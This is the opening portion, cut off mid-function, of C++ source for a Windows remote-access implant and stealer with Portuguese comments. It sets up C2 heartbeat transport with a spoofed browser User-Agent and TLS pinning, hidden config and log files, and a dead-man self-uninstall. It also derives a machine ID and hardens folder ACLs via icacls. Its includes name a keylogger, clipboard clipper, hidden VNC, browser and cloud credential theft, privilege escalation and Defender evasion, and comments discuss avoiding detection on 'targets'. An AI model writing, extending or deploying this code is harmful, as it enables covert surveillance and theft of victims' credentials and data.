#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <sddl.h>
#include <cstring>
#include <tlhelp32.h>
#include <dpapi.h>
#include <bcrypt.h>

extern "C" long spoof_num(unsigned long ssn, unsigned long gadget, void* arg1);
#include <iphlpapi.h>
#include <winhttp.h>

#ifndef WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY
#define WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY 4
#endif

#include "agent_naming.h"
#include "abe_v20.h"
#include "cert_store.h"
#include "cloud_creds.h"
#include "vaults.h"
#include "capabilities.h"
#include "potato.h"
#include "chrome_cdp.h"
#include "conpty.h"
#include "anti_forensics.h"
#include "module_loader.h"
#include "c2_session.h"
#include "self_update.h"
#include "remote_agent.h"
#include "agent_defaults.h"
#include "crypto.h"
#include "tls_pin.h"
#include "discord.h"
#include "dxgi_capture.h"
#include "file_utils.h"
#include "windows_vault.h"
#include "hardening.h"
#include "evasion_extra.h"
#include "hvnc.h"
#include "clipper.h"
#include "aes_puro.h"
#include "payload_key.h"
#include "stage_crypto.h"
#include "paths.h"
#include "keylog_live.h"
#include "keylogger.h"
#include "media_capture.h"
#include "mic_stream.h"
#include "persistence.h"
#include "remote_ops.h"
#include "screen_stream.h"
#include "screenshots.h"
#include "stealth_runtime.h"
#include "defender_guard.h"
#include "syscall_api.h"
extern "C" {
#include "third_party/coffloader/COFFLoader.h"
#include "third_party/coffloader/beacon_compatibility.h"
}
#include "tpm_identity.h"

#include <algorithm>
#include <atomic>
#include <chrono>
#include <ctime>
#include <cstdio>
#include <cstdlib>
#include <functional>
#include <iterator>
#include <set>
#include <sstream>
#include <string>
#include <thread>
#include <utility>
#include <vector>

#include "stack_spoof_api.h"
#include "migration.h"

namespace {

struct AgentConfig {
    std::wstring server;
    std::wstring token;
    std::wstring id;
};

std::wstring module_path() {
    std::vector<wchar_t> buffer(MAX_PATH);
    for (;;) {
        const DWORD copied = GetModuleFileNameW(
            nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) {
            return std::wstring(buffer.data(), copied);
        }
        buffer.resize(buffer.size() * 2);
    }
}

// Instalacao gerenciada pelo INSTALAR-2PLAYERS.cmd: o loader mora em
// ProgramData\2PLAYERS\2p_loader.exe e o proprio instalador cria o Run e a
// tarefa SYSTEM. Nesse modo o agente nao cria copia hospedeira, Run, COM,
// servico nem tarefa propria: essas acoes duplicadas eram o gatilho do
// Behavior:Win32/Execution.A!ml no Defender.
bool launched_from_installer_loader() {
    const std::wstring self = module_path();
    if (self.empty()) return false;
    wchar_t programdata[1024] = {};
    if (GetEnvironmentVariableW(L"ProgramData", programdata,
                                static_cast<DWORD>(std::size(programdata))) == 0) {
        return false;
    }
    const std::wstring loader = join_path(
        join_path(programdata, L"2PLAYERS"), L"2p_loader.exe");
    return _wcsicmp(self.c_str(), loader.c_str()) == 0;
}

std::wstring state_dir() {
    // Pasta derivada por maquina (OneDrive\logs). O caminho antigo
    // (%LOCALAPPDATA%\Microsoft\Windows) era IOC de frota: o Windows nao
    // escreve ali e um unico sample entregava o caminho de todos os alvos.
    const std::wstring derived = naming::state_dir();
    if (!derived.empty()) {
        ensure_directory(derived);
        return derived;
    }
    const std::wstring dir = join_path(
        get_known_folder(CSIDL_LOCAL_APPDATA), OBW(L"Microsoft\\Windows"));
    ensure_directory(dir);
    return dir;
}

std::wstring config_path() {
    return join_path(state_dir(), OBW(L"cfg.dat"));
}

std::wstring migration_config_path();

bool dpapi_encrypt(const std::string& plain, std::string& protected_out) {
    DATA_BLOB in = {};
    in.pbData = reinterpret_cast<BYTE*>(const_cast<char*>(plain.data()));
    in.cbData = static_cast<DWORD>(plain.size());
    DATA_BLOB out = {};
    if (!CryptProtectData(&in, L"2PLAYERS migrate", nullptr, nullptr, nullptr,
                          CRYPTPROTECT_UI_FORBIDDEN, &out) || !out.pbData) {
        return false;
    }
    protected_out.assign("2PENC1", 6);
    protected_out.append(reinterpret_cast<const char*>(out.pbData), out.cbData);
    LocalFree(out.pbData);
    return true;
}

bool dpapi_decrypt(const std::string& protected_in, std::string& plain) {
    if (protected_in.size() < 6 || protected_in.compare(0, 6, "2PENC1") != 0) {
        plain = protected_in;
        return true;
    }
    DATA_BLOB in = {};
    in.pbData = reinterpret_cast<BYTE*>(const_cast<char*>(protected_in.data() + 6));
    in.cbData = static_cast<DWORD>(protected_in.size() - 6);
    DATA_BLOB out = {};
    if (!CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr,
                            CRYPTPROTECT_UI_FORBIDDEN, &out) || !out.pbData) {
        return false;
    }
    plain.assign(reinterpret_cast<const char*>(out.pbData), out.cbData);
    LocalFree(out.pbData);
    return true;
}

bool read_migration_config_text(std::string& text) {
    std::vector<BYTE> bytes;
    if (!read_all_bytes(migration_config_path(), bytes) || bytes.empty()) return false;
    const std::string raw(bytes.begin(), bytes.end());
    return dpapi_decrypt(raw, text) && !text.empty();
}

std::wstring new_migration_config_path() {
    wchar_t suffix[64] = {};
    wsprintfW(suffix, L"migration_%lu_%llu.cfg",
              GetCurrentProcessId(), static_cast<unsigned long long>(GetTickCount64()));
    return join_path(state_dir(), suffix);
}

std::wstring migration_config_path() {
    // O stage novo procura o migration*.cfg mais recente; cada handoff grava
    // um nome unico, evitando o lock/estado do arquivo antigo.
    const std::wstring dir = state_dir();
    if (dir.empty()) return {};
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(dir, L"migration*.cfg").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        std::wstring newest;
        FILETIME best = {};
        do {
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            if (newest.empty() || CompareFileTime(&data.ftLastWriteTime, &best) > 0) {
                best = data.ftLastWriteTime;
                newest = join_path(dir, data.cFileName);
            }
        } while (FindNextFileW(find, &data));
        FindClose(find);
        if (!newest.empty()) return newest;
    }
    return join_path(dir, OBW(L"migration2.cfg"));
}

// Carimbo de build determinístico: SOURCE_DATE_EPOCH (padrão de builds
// reproduzíveis) ou __DATE__/__TIME__ quando ausente.
const char* build_stamp() {
    static char texto[48] = {};
    if (texto[0]) return texto;
    const char* sde = std::getenv("SOURCE_DATE_EPOCH");
    if (sde) {
        const time_t t = static_cast<time_t>(std::strtoll(sde, nullptr, 10));
        const struct tm* tmv = std::gmtime(&t);
        if (tmv) {
            static const char* meses[] = {"Jan", "Feb", "Mar", "Apr", "May", "Jun",
                                          "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"};
            std::snprintf(texto, sizeof(texto), "%s %2d %d %02d:%02d:%02d",
                          meses[tmv->tm_mon % 12], tmv->tm_mday, tmv->tm_year + 1900,
                          tmv->tm_hour, tmv->tm_min, tmv->tm_sec);
            return texto;
        }
    }
    std::snprintf(texto, sizeof(texto), "%s %s", __DATE__, __TIME__);
    return texto;
}

void agent_log(const std::string& message) {
    const std::wstring path = join_path(state_dir(), OBW(L"log.dat"));
    append_utf8_file(path, message + "\r\n");
    SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_HIDDEN);
}

// ------------------------------------------------------------- dead-man switch
// Ultimo contato bom fica em disco (sobrevive a reboot). Se o painel nao
// responde ha N dias, o alvo se limpa: operacao perdida nao fica plantada.
constexpr long long kDeadmanDefaultDays = 7;

long long deadman_days() {
    wchar_t text[16] = {};
    if (GetEnvironmentVariableW(L"GRABBER_DEADMAN_DAYS", text,
                                std::size(text)) > 0) {
        const long value = std::strtol(narrow_utf8(text).c_str(), nullptr, 10);
        if (value > 0) return value;
    }
    return kDeadmanDefaultDays;
}

std::wstring deadman_path() {
    return join_path(state_dir(), OBW(L"h.dat"));
}

long long deadman_read() {
    std::vector<BYTE> bytes;
    if (!read_all_bytes(deadman_path(), bytes) || bytes.size() != 8) return 0;
    long long value = 0;
    std::memcpy(&value, bytes.data(), 8);
    return value;
}

void deadman_write(long long value) {
    const std::wstring path = deadman_path();
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    DWORD wrote = 0;
    WriteFile(file, &value, sizeof(value), &wrote, nullptr);
    CloseHandle(file);
}

void deadman_tick(bool heartbeat_ok) {
    const long long now = static_cast<long long>(std::time(nullptr));
    const long long last = deadman_read();
    if (last <= 0) {
        deadman_write(now);
        return;
    }
    if (heartbeat_ok) {
        if (now - last >= 600) deadman_write(now);  // no maximo 1 escrita/10 min
        return;
    }
    if (now - last > deadman_days() * 86400LL) {
        agent_log("deadman_disparado");
        op_uninstall();
    }
}

std::wstring registry_string(HKEY root, const wchar_t* subkey,
                             const wchar_t* value) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_READ | KEY_WOW64_64KEY,
                      &key) != ERROR_SUCCESS) {
        return {};
    }
    wchar_t data[1024] = {};
    DWORD bytes = sizeof(data) - sizeof(wchar_t);
    DWORD type = 0;
    const LONG result = RegQueryValueExW(
        key, value, nullptr, &type, reinterpret_cast<BYTE*>(data),
        &bytes);
    RegCloseKey(key);
    return result == ERROR_SUCCESS &&
                   (type == REG_SZ || type == REG_EXPAND_SZ)
        ? std::wstring(data)
        : std::wstring();
}

// Id que nao muda com IP, com rede, com reboot nem com troca de operadora.
// MachineGuid e o primeiro; se ele nao existir, cai para serial do volume +
// nome do computador. Nunca para o relogio era isso que fazia cada boot
// virar um alvo novo, e um alvo novo e um alvo perdido.
bool running_as_system_token() {
    static const bool system = [] {
        HANDLE token = nullptr;
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
        DWORD needed = 0;
        GetTokenInformation(token, TokenUser, nullptr, 0, &needed);
        std::vector<unsigned char> buffer(needed);
        bool is_system = false;
        if (needed && GetTokenInformation(token, TokenUser, buffer.data(), needed, &needed)) {
            const auto* user = reinterpret_cast<const TOKEN_USER*>(buffer.data());
            wchar_t* sid_text = nullptr;
            if (ConvertSidToStringSidW(user->User.Sid, &sid_text) && sid_text) {
                is_system = _wcsicmp(sid_text, L"S-1-5-18") == 0;
                LocalFree(sid_text);
            }
        }
        if (token) CloseHandle(token);
        return is_system;
    }();
    return system;
}

// O user e o SYSTEM do mesmo host nao disputam mais a mesma fila. O sufixo so
// entra no SYSTEM: o alvo de usuario mantem o id historico e nao se perde na
// atualizacao.
std::string agent_wire_id(const AgentConfig& config) {
    const std::string base = narrow_utf8(config.id);
    if (running_as_system_token() && base.size() < 120) return base + "-sys";
    return base;
}

std::wstring stable_machine_id() {
    const std::wstring guid = registry_string(
        HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Cryptography",
        L"MachineGuid");
    if (!guid.empty()) return guid;

    std::wstring seed;
    wchar_t computer[256] = {};
    DWORD computer_length = static_cast<DWORD>(std::size(computer));
    if (GetComputerNameW(computer, &computer_length)) seed += computer;

    wchar_t windows_dir[MAX_PATH] = {};
    if (GetWindowsDirectoryW(windows_dir,
                             static_cast<DWORD>(std::size(windows_dir)))) {
        const std::wstring drive(windows_dir, 3);
        DWORD serial = 0;
        if (GetVolumeInformationW(drive.c_str(), nullptr, 0, &serial, nullptr,
                                  nullptr, nullptr, 0)) {
            seed += L"-" + std::to_wstring(serial);
        }
    }
    if (seed.empty()) seed = L"windows";

    unsigned long long hash = 1469598103934665603ull;
    for (const wchar_t ch : seed) {
        hash ^= static_cast<unsigned long long>(
            static_cast<unsigned short>(ch));
        hash *= 1099511628211ull;
    }
    wchar_t text[32] = {};
    swprintf(text, std::size(text), L"2p-%016llX", hash);
    return std::wstring(text);
}

AgentConfig load_config() {
    AgentConfig config;
    std::vector<BYTE> bytes;
    wchar_t migrated[8] = {};
    const bool use_migration = GetEnvironmentVariableW(
        L"GRABBER_MIGRATED", migrated, static_cast<DWORD>(std::size(migrated))) > 0 &&
        wcscmp(migrated, L"1") == 0;
    bool read = false;
    std::string text;
    if (use_migration) {
        read = read_migration_config_text(text);
    }
    if (!read) {
        bytes.clear();
        if (read_all_bytes(config_path(), bytes) && !bytes.empty()) {
            text.assign(bytes.begin(), bytes.end());
            read = true;
        }
    }
    if (!read) {
        read = read_migration_config_text(text);
    }
    if (read) {
        std::istringstream input(text);
        std::string line;
        while (std::getline(input, line)) {
            if (!line.empty() && line.back() == '\r') line.pop_back();
            const size_t separator = line.find('=');
            if (separator == std::string::npos) continue;
            const std::string key = line.substr(0, separator);
            const std::string value = line.substr(separator + 1);
            if (key == "server") config.server = widen_utf8(value);
            else if (key == XOBF("token")) config.token = widen_utf8(value);
            else if (key == "id") config.id = widen_utf8(value);
        }
    }
    if (config.id.empty()) {
        config.id = stable_machine_id();
    }
    return config;
}

bool save_config(const AgentConfig& config) {
    std::ostringstream output;
    output << "server=" << narrow_utf8(config.server) << "\r\n";
    output << XOBF("token=")<< narrow_utf8(config.token) << "\r\n";
    output << "id=" << narrow_utf8(config.id) << "\r\n";
    const bool saved = write_utf8_file(config_path(), output.str());
    if (saved) {
        SetFileAttributesW(config_path().c_str(), FILE_ATTRIBUTE_HIDDEN);
    }
    return saved;
}

std::string json_escape(const std::string& value) {
    std::string result;
    for (char ch : value) {
        switch (ch) {
            case '\\': result += "\\\\"; break;
            case '"': result += "\\\""; break;
            case '\r': result += "\\r"; break;
            case '\n': result += "\\n"; break;
            case '\t': result += "\\t"; break;
            default:
                if (static_cast<unsigned char>(ch) >= 0x20) {
                    result.push_back(ch);
                }
        }
    }
    return result;
}

std::string json_string(const std::string& json, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return {};
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return {};
    position = json.find('"', position + 1);
    if (position == std::string::npos) return {};
    std::string result;
    bool escaped = false;
    for (++position; position < json.size(); ++position) {
        const char ch = json[position];
        if (escaped) {
            switch (ch) {
                case 'n': result.push_back('\n'); break;
                case 'r': result.push_back('\r'); break;
                case 't': result.push_back('\t'); break;
                case '"': result.push_back('"'); break;
                case '\\': result.push_back('\\'); break;
                default: result.push_back(ch); break;
            }
            escaped = false;
        } else if (ch == '\\') {
            escaped = true;
        } else if (ch == '"') {
            break;
        } else {
            result.push_back(ch);
        }
    }
    return result;
}

bool json_bool(const std::string& json, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return false;
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return false;
    ++position;
    while (position < json.size() &&
           std::isspace(static_cast<unsigned char>(json[position]))) {
        ++position;
    }
    return json.compare(position, 4, "true") == 0;
}

double json_number(const std::string& json, const std::string& key,
                   double fallback = 0.0) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return fallback;
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return fallback;
    char* end = nullptr;
    const double value =
        std::strtod(json.c_str() + position + 1, &end);
    return end == json.c_str() + position + 1 ? fallback : value;
}

std::string json_object(const std::string& json, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return "{}";
    position = json.find('{', position + marker.size());
    if (position == std::string::npos) return "{}";
    int depth = 0;
    bool in_string = false, escaped = false;
    for (size_t i = position; i < json.size(); ++i) {
        const char ch = json[i];
        if (in_string) {
            if (escaped) escaped = false;
            else if (ch == '\\') escaped = true;
            else if (ch == '"') in_string = false;
        } else if (ch == '"') {
            in_string = true;
        } else if (ch == '{') {
            ++depth;
        } else if (ch == '}' && --depth == 0) {
            return json.substr(position, i - position + 1);
        }
    }
    return "{}";
}

std::vector<std::string> command_objects(const std::string& json) {
    std::vector<std::string> result;
    const size_t array_start = json.find("\"commands\"");
    if (array_start == std::string::npos) return result;
    int depth = 0;
    bool in_string = false, escaped = false;
    size_t object_start = std::string::npos;
    for (size_t i = array_start; i < json.size(); ++i) {
        const char ch = json[i];
        if (in_string) {
            if (escaped) escaped = false;
            else if (ch == '\\') escaped = true;
            else if (ch == '"') in_string = false;
        } else if (ch == '"') {
            in_string = true;
        } else if (ch == '{') {
            if (depth == 0) object_start = i;
            ++depth;
        } else if (ch == '}' && depth > 0) {
            --depth;
            if (depth == 0 && object_start != std::string::npos) {
                result.push_back(json.substr(object_start,
                                             i - object_start + 1));
                object_start = std::string::npos;
            }
        }
    }
    return result;
}

// ---------------------------------------------------------------- transporte
// Sessao WinHTTP reaproveitada entre requisicoes: um handshake TLS por conexao,
// nao um por heartbeat. Se a conexao morrer (troca de rede, suspend, tunel
// novo), o pool e descartado e a proxima chamada abre outra.
struct http_pool_t {
    HINTERNET session = nullptr;
    HINTERNET connection = nullptr;
    std::wstring host;
    INTERNET_PORT port = 0;
    bool secure = false;
    unsigned long access_type = 0;
    std::wstring proxy;
};

http_pool_t& http_pool() {
    static http_pool_t pool;
    return pool;
}

void http_pool_reset() {
    http_pool_t& pool = http_pool();
    if (pool.connection) WinHttpCloseHandle(pool.connection);
    if (pool.session) WinHttpCloseHandle(pool.session);
    pool.connection = nullptr;
    pool.session = nullptr;
    pool.host.clear();
    pool.port = 0;
    pool.secure = false;
    pool.access_type = 0;
    pool.proxy.clear();
}

bool host_is_loopback(std::wstring host) {
    std::transform(host.begin(), host.end(), host.begin(), [](wchar_t ch) {
        return static_cast<wchar_t>(std::towlower(ch));
    });
    if (!host.empty() && host.front() == L'[') host.erase(host.begin());
    if (!host.empty() && host.back() == L']') host.pop_back();
    return host == L"localhost" || host == L"::1" || host.rfind(L"127.", 0) == 0;
}

// Proxy lido do WinHTTP (AUTOMATIC_PROXY cobre IE/WinHTTP e PAC). Loopback
// nunca vai por proxy, senao o laboratorio local quebra. GRABBER_HTTP_PROXY
// forca um proxy explicito para teste/operacao.
unsigned long http_access_type(const std::wstring& host, std::wstring& proxy) {
    proxy.clear();
    if (host_is_loopback(host)) return WINHTTP_ACCESS_TYPE_NO_PROXY;
    wchar_t env[2048] = {};
    if (GetEnvironmentVariableW(L"GRABBER_HTTP_PROXY", env,
                                static_cast<DWORD>(std::size(env))) > 0 &&
        env[0]) {
        // "none"/"direct": forca conexao direta. Em sessao de servico o
        // auto-proxy do WinHTTP pode ficar preso em WPAD e nunca abrir o
        // socket; o C2 nao depende de proxy.
        const std::wstring value(env);
        if (_wcsicmp(value.c_str(), L"none") == 0 ||
            _wcsicmp(value.c_str(), L"direct") == 0 ||
            _wcsicmp(value.c_str(), L"off") == 0 ||
            _wcsicmp(value.c_str(), L"no") == 0) {
            return WINHTTP_ACCESS_TYPE_NO_PROXY;
        }
        proxy = env;
        return WINHTTP_ACCESS_TYPE_NAMED_PROXY;
    }
    return WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY;
}

// User-Agent de navegador real: o nome do agente nao vai mais em toda requisicao
const wchar_t kUserAgent[] =
    L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    L"(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

bool http_request(const std::wstring& method,
                  const std::wstring& url,
                  const std::string& body,
                  const std::wstring& content_type,
                  std::string& response,
                  DWORD& status,
                  const std::wstring& extra_headers = std::wstring(),
                  bool apply_pin = true) {
    response.clear();
    status = 0;
    URL_COMPONENTS components = {};
    components.dwStructSize = sizeof(components);
    components.dwSchemeLength = -1;
    components.dwHostNameLength = -1;
    components.dwUrlPathLength = -1;
    components.dwExtraInfoLength = -1;
    if (!WinHttpCrackUrl(url.c_str(), static_cast<DWORD>(url.size()), 0,
                         &components)) {
        return false;
    }
    const std::wstring host(components.lpszHostName,
                            components.dwHostNameLength);
    std::wstring path(components.lpszUrlPath,
                      components.dwUrlPathLength);
    if (components.lpszExtraInfo && components.dwExtraInfoLength) {
        path.append(components.lpszExtraInfo,
                    components.dwExtraInfoLength);
    }
    std::wstring proxy;
    const unsigned long access = http_access_type(host, proxy);
    http_pool_t& pool = http_pool();
    if (pool.session && (pool.access_type != access || pool.proxy != proxy)) {
        http_pool_reset();
    }
    if (!pool.session) {
        pool.access_type = access;
        pool.proxy = proxy;
        if (access == WINHTTP_ACCESS_TYPE_NAMED_PROXY) {
            pool.session = WinHttpOpen(
                kUserAgent, access, proxy.c_str(), WINHTTP_NO_PROXY_BYPASS, 0);
        } else {
            pool.session = WinHttpOpen(
                kUserAgent, access, WINHTTP_NO_PROXY_NAME,
                WINHTTP_NO_PROXY_BYPASS, 0);
            if (!pool.session && access == WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY) {
                // Build sem suporte a auto-proxy: ainda respeita o proxy padrao.
                pool.access_type = WINHTTP_ACCESS_TYPE_DEFAULT_PROXY;
                pool.session = WinHttpOpen(
                    kUserAgent, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
            }
        }
        if (!pool.session) {
            pool.access_type = WINHTTP_ACCESS_TYPE_NO_PROXY;
            pool.session = WinHttpOpen(
                kUserAgent, WINHTTP_ACCESS_TYPE_NO_PROXY,
                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        }
        if (!pool.session) return false;
        WinHttpSetTimeouts(pool.session, 15000, 15000, 30000, 30000);
    }
    const bool secure = components.nScheme == INTERNET_SCHEME_HTTPS;
    if (!pool.connection || pool.host != host ||
        pool.port != components.nPort || pool.secure != secure) {
        if (pool.connection) WinHttpCloseHandle(pool.connection);
        pool.connection = nullptr;
        pool.connection = WinHttpConnect(pool.session, host.c_str(),
                                         components.nPort, 0);
        if (!pool.connection) {
            http_pool_reset();
            return false;
        }
        pool.host = host;
        pool.port = components.nPort;
        pool.secure = secure;
    }
    DWORD flags = secure ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(
        pool.connection, method.c_str(), path.c_str(), nullptr,
        WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) {
        http_pool_reset();
        return false;
    }
    const std::wstring headers =
        L"Content-Type: " + content_type + L"\r\n" + extra_headers;
    if (secure && apply_pin) {
        std::string tls_err;
        if (!tls_apply_request(request, &tls_err)) {
            WinHttpCloseHandle(request);
            http_pool_reset();
            return false;
        }
    }
    BOOL sent = WinHttpSendRequest(
        request, headers.c_str(), static_cast<DWORD>(headers.size()),
        body.empty() ? nullptr : const_cast<char*>(body.data()),
        static_cast<DWORD>(body.size()), static_cast<DWORD>(body.size()), 0);
    if (sent) sent = WinHttpReceiveResponse(request, nullptr);
    // Pin opcional para o C2. Sem GRABBER_TLS_PIN, HTTPS usa a cadeia do
    // Windows (Let's Encrypt/CA publica), que e o modo compativel com renovacao.
    // Com pin configurado, continua exigindo o SHA-256 exato do certificado.
    if (sent && secure && apply_pin) {
        const std::string pin = tls_pin_from_env();
        if (!pin.empty()) {
            std::string pin_err;
            if (!tls_pin_verify(request, pin, &pin_err)) {
                WinHttpCloseHandle(request);
                http_pool_reset();
                return false;
            }
        }
    }
    DWORD size = sizeof(status);
    if (sent) {
        WinHttpQueryHeaders(
            request,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX, &status, &size,
            WINHTTP_NO_HEADER_INDEX);
    }
    if (sent) {
        DWORD available = 0;
        do {
            available = 0;
            if (!WinHttpQueryDataAvailable(request, &available)) break;
            if (available == 0) break;
            std::vector<char> buffer(available);
            DWORD read = 0;
            if (!WinHttpReadData(request, buffer.data(), available,
                                 &read)) {
                break;
            }
            response.append(buffer.data(), read);
        } while (available > 0);
    }
    WinHttpCloseHandle(request);
    if (!sent) http_pool_reset();
    return sent && status >= 200 && status < 300;
}

// Chave do implant (build por mensalista). O agente assina o heartbeat com
// HMAC-SHA256(id|timestamp); o painel confere com o segredo guardado. Sem isso,
// um exe vazado bastava para se passar pelo assinante.
std::vector<BYTE> g_implant_key;

std::wstring implant_signature_header(const AgentConfig& config) {
    if (g_implant_key.empty()) return std::wstring();
    const long long stamp = static_cast<long long>(std::time(nullptr));
    const std::string message =
        narrow_utf8(config.token) + "|" + std::to_string(stamp);
    const std::string signature = hmac_sha256_hex(g_implant_key, message);
    if (signature.empty()) return std::wstring();
    return L"X-Implant-Sig: " + widen_utf8(std::to_string(stamp)) + L"." +
           widen_utf8(signature) + L"\r\n";
}

std::wstring migration_implant_key_path() {
    // Fallback antigo; o caminho principal e migration.cfg no state_dir.
    return migration_config_path();
}

std::string env_utf8(const wchar_t* name) {
    const DWORD need = GetEnvironmentVariableW(name, nullptr, 0);
    if (!need) return {};
    std::wstring value(need, L'\0');
    const DWORD got = GetEnvironmentVariableW(name, value.data(), need);
    if (!got) return {};
    value.resize(got);
    return narrow_utf8(value);
}

void save_migration_implant_key(const AgentConfig& config) {
    static const char* digits = "0123456789abcdef";
    std::string hex;
    hex.reserve(g_implant_key.size() * 2);
    for (const BYTE byte : g_implant_key) {
        hex.push_back(digits[(byte >> 4) & 0x0F]);
        hex.push_back(digits[byte & 0x0F]);
    }
    std::string client_pfx = env_utf8(L"GRABBER_CLIENT_PFX");
    std::string client_pass = env_utf8(L"GRABBER_CLIENT_PASS");
    const std::string tls_pin = env_utf8(L"GRABBER_TLS_PIN");
    if (client_pfx.empty()) {
        std::wstring programdata;
        wchar_t env_programdata[1024] = {};
        if (GetEnvironmentVariableW(L"ProgramData", env_programdata,
                                    static_cast<DWORD>(std::size(env_programdata))) > 0) {
            const std::wstring dir = join_path(env_programdata, L"2Players");
            std::vector<BYTE> pfx;
            if (read_all_bytes(join_path(dir, L"c2-client.pfx"), pfx) && !pfx.empty()) {
                client_pfx = b64_encode(pfx);
            }
            if (client_pass.empty()) {
                std::vector<BYTE> pass_bytes;
                if (read_all_bytes(join_path(dir, L"c2-client.pass"), pass_bytes) &&
                    !pass_bytes.empty()) {
                    client_pass.assign(pass_bytes.begin(), pass_bytes.end());
                }
            }
        }
    }
    std::string content =
        "server=" + narrow_utf8(config.server) + "\r\n" +
        XOBF("token=")+ narrow_utf8(config.token) + "\r\n" +
        "id=" + narrow_utf8(config.id) + "\r\n" +
        "implant_key=" + hex + "\r\n" +
        "tls_pin=" + tls_pin + "\r\n" +
        "client_pass=" + client_pass + "\r\n" +
        "client_pfx=" + client_pfx + "\r\n";
    const std::wstring path = new_migration_config_path();
    std::string protected_content;
    if (dpapi_encrypt(content, protected_content) &&
        write_utf8_file(path, protected_content)) {
        SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_HIDDEN);
        agent_log("migration_cfg_ok len=" + std::to_string(content.size()) +
                  " dpapi=1");
    } else {
        agent_log("migration_cfg_falhou");
    }
}

std::wstring current_user_sid_string() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return {};
    DWORD needed = 0;
    GetTokenInformation(token, TokenUser, nullptr, 0, &needed);
    if (!needed) { CloseHandle(token); return {}; }
    std::vector<BYTE> buffer(needed);
    if (!GetTokenInformation(token, TokenUser, buffer.data(), needed, &needed)) {
        CloseHandle(token);
        return {};
    }
    CloseHandle(token);
    const auto* user = reinterpret_cast<const TOKEN_USER*>(buffer.data());
    LPWSTR sid = nullptr;
    if (!ConvertSidToStringSidW(user->User.Sid, &sid) || !sid) return {};
    std::wstring text(sid);
    LocalFree(sid);
    return text;
}

void harden_state_dir_acl() {
    const std::wstring dir = state_dir();
    const std::wstring sid = current_user_sid_string();
    if (dir.empty() || sid.empty()) return;
    wchar_t exe[MAX_PATH] = {};
    if (!ExpandEnvironmentStringsW(L"%SystemRoot%\\System32\\icacls.exe", exe, MAX_PATH)) return;
    // O /T com (OI)(CI) aplica heranca aos filhos; em algumas builds o
    // arquivo fica sem ACE propria (DACL vazia) e nem SYSTEM consegue ler
    // cfg.dat no boot seguinte. Adiciona tambem ACEs diretas (sem flags de
    // heranca) para que os arquivos continuem acessiveis.
    std::wstring command = L"\"" + std::wstring(exe) + L"\" \"" + dir +
        L"\" /inheritance:r /grant:r \"*" + sid + L":(OI)(CI)F\" "
        L"/grant:r \"*S-1-5-18:(OI)(CI)F\" "
        L"/grant:r \"*S-1-5-32-544:(OI)(CI)F\" "
        L"/grant \"*" + sid + L":F\" "
        L"/grant \"*S-1-5-18:F\" "
        L"/grant \"*S-1-5-32-544:F\" /T /C /Q";
    std::vector<wchar_t> mutable_command(command.begin(), command.end());
    mutable_command.push_back(0);
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(exe, mutable_command.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &process)) {
        agent_log("state_acl_falhou");
        return;
    }
    const DWORD wait = WaitForSingleObject(process.hProcess, 5000);
    if (wait == WAIT_TIMEOUT) TerminateProcess(process.hProcess, 1);
    DWORD code = 1;
    GetExitCodeProcess(process.hProcess, &code);
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    agent_log(std::string("state_acl=") + (code == 0 ? "ok" : "erro"));
}

void cleanup_migration_configs() {
    // O stage novo ja leu server/token/key/pin/PFX para a memoria. Remove os
    // arquivos de handoff e stages antigos para nao deixar segredos/codigo.
    const std::wstring dir = state_dir();
    if (dir.empty()) return;
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(dir, L"migration*.cfg").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            DeleteFileW(join_path(dir, data.cFileName).c_str());
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
    const std::wstring self = module_path();
